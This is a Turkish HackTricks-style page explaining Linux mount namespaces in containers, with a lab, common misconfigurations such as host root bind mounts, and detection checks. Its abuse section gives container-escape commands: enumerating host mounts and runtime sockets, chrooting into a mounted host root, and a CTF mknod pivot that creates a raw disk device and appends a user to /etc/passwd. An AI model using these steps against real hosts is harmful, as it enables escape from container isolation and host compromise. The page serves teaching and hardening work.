# <span class="translation-source-anchor" id="mount-namespace"></span>Bağlama Ad Alanı

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel bakış

Bağlama ad alanı, bir sürecin gördüğü **bağlama tablosunu** denetler. Kök dosya sistemi, bağlama bağlamaları, tmpfs bağlamaları, procfs görünümü, sysfs erişimi ve çalışma zamanına özgü pek çok yardımcı bağlama bu bağlama tablosu üzerinden ifade edildiği için bu, kapsayıcı yalıtımının en önemli özelliklerinden biridir. İki süreç de `/`, `/proc`, `/sys` veya `/tmp` yollarına erişebilir; ancak bu yolların hangi konuma karşılık geldiği, içinde bulundukları bağlama ad alanına bağlıdır.

Kapsayıcı güvenliği açısından bakıldığında bağlama ad alanı, çoğu zaman “özenle hazırlanmış bir uygulama dosya sistemi” ile “bu süreç ana makinenin dosya sistemini doğrudan görebilir veya etkileyebilir” arasındaki farktır. Bu nedenle bağlama bağlamaları, `hostPath` birimleri, ayrıcalıklı bağlama işlemleri ve yazılabilir `/proc` ya da `/sys` erişimleri bu ad alanıyla yakından ilişkilidir.

## <span class="translation-source-anchor" id="operation"></span>İşleyiş

Bir çalışma zamanı kapsayıcıyı başlattığında genellikle yeni bir bağlama ad alanı oluşturur, kapsayıcı için bir kök dosya sistemi hazırlar, gerektiğinde procfs ve diğer yardımcı dosya sistemlerini bağlar, ardından isteğe bağlı olarak bağlama bağlamaları, tmpfs bağlamaları, gizli bilgileri, yapılandırma eşlemelerini veya ana makine yollarını ekler. Süreç ad alanı içinde çalışmaya başladıktan sonra gördüğü bağlama kümesi, büyük ölçüde ana makinenin varsayılan görünümünden ayrışır. Ana makine hâlâ alttaki gerçek dosya sistemini görebilir; ancak kapsayıcı, çalışma zamanının kendisi için oluşturduğu görünümü görür.

Bu güçlü bir özelliktir; çünkü ana makine her şeyi yönetmeye devam etse de kapsayıcının kendine ait bir kök dosya sistemi olduğuna inanmasını sağlar. Ancak tehlikelidir de; çalışma zamanı yanlış bağlamayı açığa çıkarırsa süreç, güvenlik modelinin geri kalanının korumak üzere tasarlanmamış olabileceği ana makine kaynaklarını bir anda görebilir.

## <span class="translation-source-anchor" id="lab"></span>Laboratuvar

Şu komutla özel bir bağlama ad alanı oluşturabilirsiniz:

```bash
sudo unshare --mount --fork bash
mount --make-rprivate /
mkdir -p /tmp/ns-lab
mount -t tmpfs tmpfs /tmp/ns-lab
mount | grep ns-lab
```

Bu ad alanının dışında başka bir kabuk açıp bağlama tablosunu incelerseniz tmpfs bağlamasının yalnızca yalıtılmış bağlama ad alanında bulunduğunu görürsünüz. Bu yararlı bir alıştırmadır; çünkü bağlama yalıtımının soyut bir teori olmadığını, çekirdeğin sürece kelimenin tam anlamıyla farklı bir bağlama tablosu sunduğunu gösterir.
Bu ad alanının dışında başka bir kabuk açıp bağlama tablosunu incelerseniz, tmpfs bağlaması yalnızca yalıtılmış bağlama ad alanında bulunur.

Kapsayıcıların içinde yapılabilecek hızlı bir karşılaştırma:

```bash
docker run --rm debian:stable-slim mount | head
docker run --rm -v /:/host debian:stable-slim mount | grep /host
```

İkinci örnek, bir çalışma zamanı yapılandırmasının dosya sistemi sınırında nasıl kolayca büyük bir gedik açabileceğini gösteriyor.

## <span class="translation-source-anchor" id="runtime-usage"></span>Çalışma Zamanı Kullanımı

Docker, Podman, containerd tabanlı yığınlar ve CRI-O, normal kapsayıcılar için özel bir bağlama ad alanından yararlanır. Kubernetes; birimler, yansıtılan gizli bilgiler, yapılandırma eşlemeleri ve `hostPath` bağlamaları için aynı mekanizmayı temel alır. Incus/LXC ortamları da bağlama ad alanlarından yoğun biçimde yararlanır; bunun başlıca nedeni, sistem kapsayıcılarının genellikle uygulama kapsayıcılarına kıyasla daha zengin ve makineye daha çok benzeyen dosya sistemleri sunmasıdır.

Bu, bir kapsayıcı dosya sistemi sorununu incelerken genellikle tek başına bir Docker tuhaflığına bakmadığınız anlamına gelir. İş yükünü başlatan platform ne olursa olsun, aslında bağlama ad alanı ve çalışma zamanı yapılandırması sorununu inceliyorsunuzdur.

## <span class="translation-source-anchor" id="misconfigurations"></span>Yanlış Yapılandırmalar

En belirgin ve tehlikeli hata, bağlama bağlamasıyla ana makinenin kök dosya sistemini veya başka bir hassas yolunu dışarı açmaktır; örneğin `-v /:/host` ya da Kubernetes'te yazılabilir bir `hostPath`. Bu noktada soru artık "kapsayıcı bir şekilde kaçabilir mi?" değil, "ana makinedeki ne kadar işe yarar içerik zaten doğrudan görülebiliyor ve yazılabiliyor?" sorusudur. Yazılabilir bir ana makine bağlama bağlaması, istismarın geri kalanını çoğu zaman yalnızca dosya yerleştirme, chroot'a geçme, yapılandırma değiştirme veya çalışma zamanı yuvası keşfetme meselesine dönüştürür.

Bir başka yaygın sorun, ana makinenin `/proc` veya `/sys` dizinlerini daha güvenli kapsayıcı görünümünü atlatacak şekilde dışarı açmaktır. Bu dosya sistemleri sıradan veri bağlamaları değildir; çekirdek ve süreç durumuna açılan arayüzlerdir. İş yükü ana makine sürümlerine doğrudan erişebiliyorsa kapsayıcı güvenliğini güçlendirmeye dayanak oluşturan varsayımların çoğu artık geçerliliğini yitirir.

Salt okunur korumalar da önemlidir. Salt okunur bir kök dosya sistemi kapsayıcıyı sihirli biçimde güvenli hâle getirmez; ancak saldırganın kullanabileceği hazırlık alanını önemli ölçüde azaltır ve kalıcılık sağlamayı, yardımcı ikili dosyaları yerleştirmeyi ve yapılandırmayı kurcalamayı zorlaştırır. Buna karşılık, yazılabilir bir kök dosya sistemi veya yazılabilir bir ana makine bağlama bağlaması saldırgana bir sonraki adımı hazırlayabileceği alanı sağlar.

## <span class="translation-source-anchor" id="abuse"></span>Kötüye Kullanım

Bağlama ad alanı kötüye kullanıldığında saldırganlar genellikle dört şeyden birini yapar. Kapsayıcının dışında kalması gereken **ana makine verilerini okurlar** . Yazılabilir bağlama bağlamaları aracılığıyla **ana makine yapılandırmasını değiştirirler** . Yetenekler ve seccomp izin veriyorsa **ek kaynakları bağlar veya yeniden bağlarlar** . Ya da kapsayıcı platformunun kendisinden daha fazla erişim talep etmelerini sağlayan **güçlü yuvalara ve çalışma zamanı durum dizinlerine ulaşırlar** .

Kapsayıcı ana makinenin dosya sistemini zaten görebiliyorsa güvenlik modeli anında değişir.

Ana makine bağlama bağlamasından şüpheleniyorsanız önce hangi kaynakların kullanılabilir olduğunu ve bunların yazılabilir olup olmadığını doğrulayın:

```bash
mount | grep -E ' /host| /mnt| /rootfs|bind'
find /host -maxdepth 2 -ls 2>/dev/null | head -n 50
touch /host/tmp/ht_test 2>/dev/null && echo "host write works"
```

Ana makinenin kök dosya sistemi okuma-yazma izinleriyle bağlanmışsa ana makineye doğrudan erişmek çoğu zaman şu kadar kolaydır:

```bash
ls -la /host
cat /host/etc/passwd | head
chroot /host /bin/bash 2>/dev/null || echo "chroot failed"
```

Amaç doğrudan chroot'a geçmek yerine ayrıcalıklı çalışma zamanı erişimiyse yuvaları ve çalışma zamanı durumunu listeleyin:

```bash
find /host/run /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
find /host -maxdepth 4 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
```

`CAP_SYS_ADMIN` mevcutsa kapsayıcının içinden yeni bağlamalar oluşturulup oluşturulamayacağını da sınayın:

```bash
mkdir -p /tmp/m
mount -t tmpfs tmpfs /tmp/m 2>/dev/null && echo "tmpfs mount works"
mount -o bind /host /tmp/m 2>/dev/null && echo "bind mount works"
```

### <span class="translation-source-anchor" id="full-example-two-shell-mknod-pivot"></span>Tam Örnek: İki Kabuklu `mknod` Sıçraması

Kapsayıcının kök kullanıcısının blok aygıtları oluşturabildiği, ana makinenin ve kapsayıcının kullanışlı bir biçimde aynı kullanıcı kimliğini paylaştığı ve saldırganın ana makinede zaten düşük ayrıcalıklı bir erişim elde ettiği durumlarda daha özel bir kötüye kullanım yolu ortaya çıkar. Bu durumda kapsayıcı `/dev/sda` gibi bir aygıt düğümü oluşturabilir ve düşük ayrıcalıklı ana makine kullanıcısı daha sonra eşleşen kapsayıcı süreci için `/proc/<pid>/root/` aracılığıyla bunu okuyabilir.<sup>[[1]](#references)</sup>

Konteynerin içinde:

```bash
cd /
mknod sda b 8 0
chmod 777 sda
echo 'augustus:x:1000:1000:augustus:/home/augustus:/bin/bash' >> /etc/passwd
/bin/sh
```

Ana makineden, konteyner kabuğunun PID’sini bulduktan sonra eşleşen düşük ayrıcalıklı kullanıcı olarak:

```bash
ps -auxf | grep /bin/sh
grep -a 'HTB{' /proc/<pid>/root/sda
```

Önemli çıkarım, CTF’de aranacak dizenin tam olarak ne olduğu değildir. Önemli olan, `/proc/<pid>/root/` üzerinden bağlama ad alanının açığa çıkmasının, cgroup aygıt ilkesinin konteynerin içinde doğrudan kullanımı engellemiş olmasına rağmen ana makine kullanıcısının konteynerde oluşturulmuş aygıt düğümlerini yeniden kullanmasına olanak tanıyabilmesidir.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Kontroller

Bu komutlar, mevcut sürecin gerçekte hangi dosya sistemi görünümünde çalıştığını göstermek içindir. Amaç; ana makineden türetilmiş bağlamaları, yazılabilir hassas yolları ve normal bir uygulama konteynerinin kök dosya sisteminden daha geniş görünen her şeyi tespit etmektir.

```bash
mount                               # Simple mount table overview
findmnt                             # Structured mount tree with source and target
cat /proc/self/mountinfo | head -n 40   # Kernel-level mount details
```

Burada dikkat edilmesi gerekenler:

- Ana makineden yapılan bağlamalar, özellikle `/`, `/proc`, `/sys`, çalışma zamanı durum dizinleri veya soket konumları hemen göze çarpmalıdır.
- Beklenmedik salt okunur-yazılır bağlamalar genellikle çok sayıdaki salt okunur yardımcı bağlamadan daha önemlidir.
- Bir yolun gerçekten ana makineden türetilmiş mi yoksa overlay destekli mi olduğunu görmek için çoğu zaman en iyi yer `mountinfo` dosyasıdır.

Bu denetimler, **bu ad alanında hangi kaynakların görünür olduğunu**, **hangilerinin ana makineden türetildiğini** ve **hangilerinin yazılabilir veya güvenlik açısından hassas olduğunu** ortaya koyar.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Konteynerler Yalan Söylediğinde: Root Yetkisiyle Kaçış ve Docker Yalıtımını Aşma](https://www.kayssel.com/post/docker-security-2/)

{{#include ../../../../../banners/hacktricks-training.md}}
